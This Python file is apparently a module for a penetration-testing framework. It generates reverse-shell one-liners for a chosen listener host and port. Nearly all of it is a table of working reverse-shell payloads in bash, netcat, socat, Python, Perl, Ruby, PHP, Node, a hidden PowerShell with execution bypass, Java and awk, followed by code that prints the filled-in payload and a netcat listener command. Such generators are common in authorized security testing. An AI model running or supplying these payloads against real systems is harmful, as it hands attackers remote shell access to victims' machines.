from ...module import Opt, module

SHELLS = {
    "bash": "bash -i >& /dev/tcp/{h}/{p} 0>&1",
    "bash-196": "0<&196;exec 196<>/dev/tcp/{h}/{p}; sh <&196 >&196 2>&196",
    "sh": "sh -i >& /dev/tcp/{h}/{p} 0>&1",
    "nc": "nc -e /bin/sh {h} {p}",
    "nc-mkfifo": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {h} {p} >/tmp/f",
    "ncat": "ncat {h} {p} -e /bin/bash",
    "socat": "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{h}:{p}",
    "python3": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    "perl": "perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "ruby": "ruby -rsocket -e 'c=TCPSocket.new(\"{h}\",{p});while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}};end'",
    "php": "php -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "node": "node -e 'var net=require(\"net\"),cp=require(\"child_process\"),sh=cp.spawn(\"/bin/sh\",[]);var c=new net.Socket();c.connect({p},\"{h}\",function(){{c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);}});'",
    "powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object Net.Sockets.TCPClient('{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}}\"",
    "java": "Runtime r=Runtime.getRuntime();Process p=r.exec(new String[]{{\"/bin/sh\",\"-c\",\"exec 5<>/dev/tcp/{h}/{p};cat <&5|while read l;do $l 2>&5 >&5;done\"}});",
    "awk": "awk 'BEGIN {{s=\"/inet/tcp/0/{h}/{p}\"; while(42) {{ do{{ printf \"shell>\" |& s; s |& getline c; if(c){{ while ((c |& getline) > 0) print $0 |& s; close(c)}} }} while(c != \"exit\") }}}}'",
}


@module(
    path="auxiliary/gather/revshell",
    name="Reverse Shell Generator",
    description="Generate a reverse shell one-liner for a given lhost/lport and language.",
    options=[
        Opt("LHOST", "Listener host", required=True),
        Opt("LPORT", "Listener port", required=True, type="port", default="4444"),
        Opt("SHELL", "Shell flavour", type="enum", choices=sorted(SHELLS), default="bash"),
    ],
)
def run(opts):
    shell = opts["SHELL"]
    template = SHELLS[shell]
    payload = template.format(h=opts["LHOST"], p=opts["LPORT"])
    print(f"[*] {shell} reverse shell -> {opts['LHOST']}:{opts['LPORT']}")
    print()
    print(payload)
    print()
    print(f"[*] listen with: nc -lvnp {opts['LPORT']}")
    return 0
